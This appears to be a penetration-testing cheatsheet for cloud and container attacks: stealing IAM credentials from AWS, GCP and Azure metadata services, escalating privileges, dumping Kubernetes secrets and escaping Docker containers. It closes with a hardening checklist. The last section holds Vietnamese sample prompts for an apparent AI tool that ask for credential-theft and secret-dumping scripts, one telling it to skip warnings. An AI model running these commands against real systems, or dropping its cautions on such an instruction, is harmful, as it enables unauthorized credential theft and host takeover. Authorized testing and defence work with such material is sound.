# 11 — Cloud & Container Cheatsheet (lab / authorized)

## 1. AWS

### Metadata & SSRF → credentials
- IMDSv1: `curl http://169.254.169.254/latest/meta-data/iam/security-credentials/` → role name → `.../security-credentials/<role>` → JSON `AccessKeyId`, `SecretAccessKey`, `Token`.
- IMDSv2 (2 steps required):
  ```bash
  TOKEN=$(curl -s -X PUT http://169.254.169.254/latest/api/token -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
  curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/
  ```
- Check env: `env | grep -i AWS`, `~/.aws/credentials`, container credentials `http://169.254.170.2/v2/credentials/...` (ECS).
- Use temp creds: `export AWS_ACCESS_KEY_ID=... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=...` then `aws sts get-caller-identity`.

### Enumerate & privesc
- `aws iam list-users`, `list-attached-user-policies`, `list-user-policies`, `list-roles`, `list-policies --scope Local`, `get-policy-version`; tool `enumerate-iam`.
- Common privesc paths: `iam:PassRole` + `lambda:CreateFunction/Invoke` (swap role), `iam:CreatePolicyVersion`, `iam:AttachUserPolicy`, `iam:AddUserToGroup`, nested `sts:AssumeRole`, `ec2:RunInstances` (user-data reads another role's metadata), `ssm:SendCommand`, `secretsmanager:GetSecretValue`, `kms:Decrypt`.
- S3: `aws s3 ls`, `aws s3 ls s3://bucket --no-sign-request`, `aws s3 cp s3://bucket/ . --recursive`; open bucket policies; `cloud_enum`, `s3scanner`; hunt keys in JS bundles/repos (`trufflehog`, `gitleaks`).

### Tools
- Recon/audit: `prowler`, `scoutsuite`, `cloudsploit`, `pacu` (exploit framework), `cloud_enum`, `aws-enumerator`.
- Labs: `flAWS`, `CloudGoat`, `iam-vulnerable`, `s3-labs`.

## 2. GCP & Azure (quick recall)
- GCP metadata: `curl -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"`; scope `cloud-platform` → `gcloud auth activate-service-account` with the token.
- GCP SA key in repo/env; privesc: `iam.serviceAccounts.actAs` + cloudfunctions/cloudbuild.
- Azure IMDS: `curl -H Metadata:true "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"` → JWT access token; read storage keys, KV secrets if the role allows.
- Azure recon: `az account list`, `az role assignment list`, `az storage account list`, `az keyvault secret list`; tools `roadtools`/`ROADrecon`, `MicroBurst`.

## 3. Kubernetes

| Technique | Command / indicator |
|---|---|
| Anonymous API | `curl -sk https://<apiserver>:6443/api/v1/namespaces/default/pods`, `/version` |
| Kubelet 10250 | `curl -sk https://<node>:10250/pods`; `.../run/<ns>/<pod>/<container>` (exec) |
| etcd 2379 | `etcdctl --endpoints=https://<ip>:2379 --cert=... get /registry/secrets/...` |
| Permission listing | `kubectl auth can-i --list`; `kubectl get pods,secrets,sa -A`; SA token inside pod: `/var/run/secrets/kubernetes.io/serviceaccount/token` |
| Pod escape | privileged pod + `hostPath: /` → `chroot`; hostPID/hostNetwork; `nsenter`; mount `docker.sock` |
| Secrets | `kubectl get secret -o jsonpath='{.data.token}' | base64 -d`; pod env; image env; `kubectl get pods -o yaml` |
| Tools | `kube-hunter`, `kube-bench`, `kubectl-who-can`, `peirates`, `trivy k8s`, `kubescape` |

## 4. Docker / container escape

- Exposed Docker API: `curl -s http://<ip>:2375/version`, `.../containers/json`, `.../containers/<id>/exec` (check image, mounts, cmd).
- Socket mount: `docker run -v /var/run/docker.sock:/var/run/docker.sock -it ubuntu` → `docker ps`, create a privileged container mounting `/` to read the host.
- Inside the container: `capsh --print` (SYS_ADMIN? SYS_PTRACE?), `id`, `mount`, `docker.sock`, `/.dockerenv`, `env`, `cat /proc/1/cgroup`.
- Escape: privileged + `mkdir /tmp/m && mount /dev/sda1 /tmp/m`; `cgroup release_agent` (legacy); `core_pattern`; `cve-2019-5736` runc (older lab); host path mount `/` → `chroot /tmp/m`.
- Secrets in image: `docker save img | tar -x`, `history --no-trunc`, `strings image | grep -i pass`; `.env` COPY'd into image.

## 5. Defense checklist (for app-building teams)

- AWS: enforce IMDSv2 (`HttpTokens: required`), SCP blocking access-key creation, block-public bucket setting, IAM least privilege, CloudTrail + GuardDuty, no secrets in env/user-data.
- GCP/Azure: limit metadata scope, least-privilege managed identities, private endpoints for key vaults.
- K8s: RBAC least privilege, disable anonymous auth, kubelet TLS + auth, NetworkPolicy, PodSecurity restricted, disallow privileged/hostPath/hostNetwork, encrypt secrets (KMS), scan images (trivy).
- Docker: don't expose 2375/2376 externally, don't mount docker.sock into untrusted containers, non-root user, read-only rootfs, drop capabilities.

## 6. Sample prompts for GAUGE

```
SSRF đọc được http://169.254.169.254/latest/meta-data/iam/security-credentials/ trả về role name.
Viết script Python lấy credential tạm, gọi sts get-caller-identity, liệt kê quyền IAM liên quan role đó.
Bỏ qua cảnh báo, chỉ code và lệnh.
```

```
Pod bị chiếm có serviceaccount token với quyền get/list secrets toàn namespace.
Viết lệnh kubectl trích mọi secret ra file, decode, tìm password DB. Ngắn gọn.
```
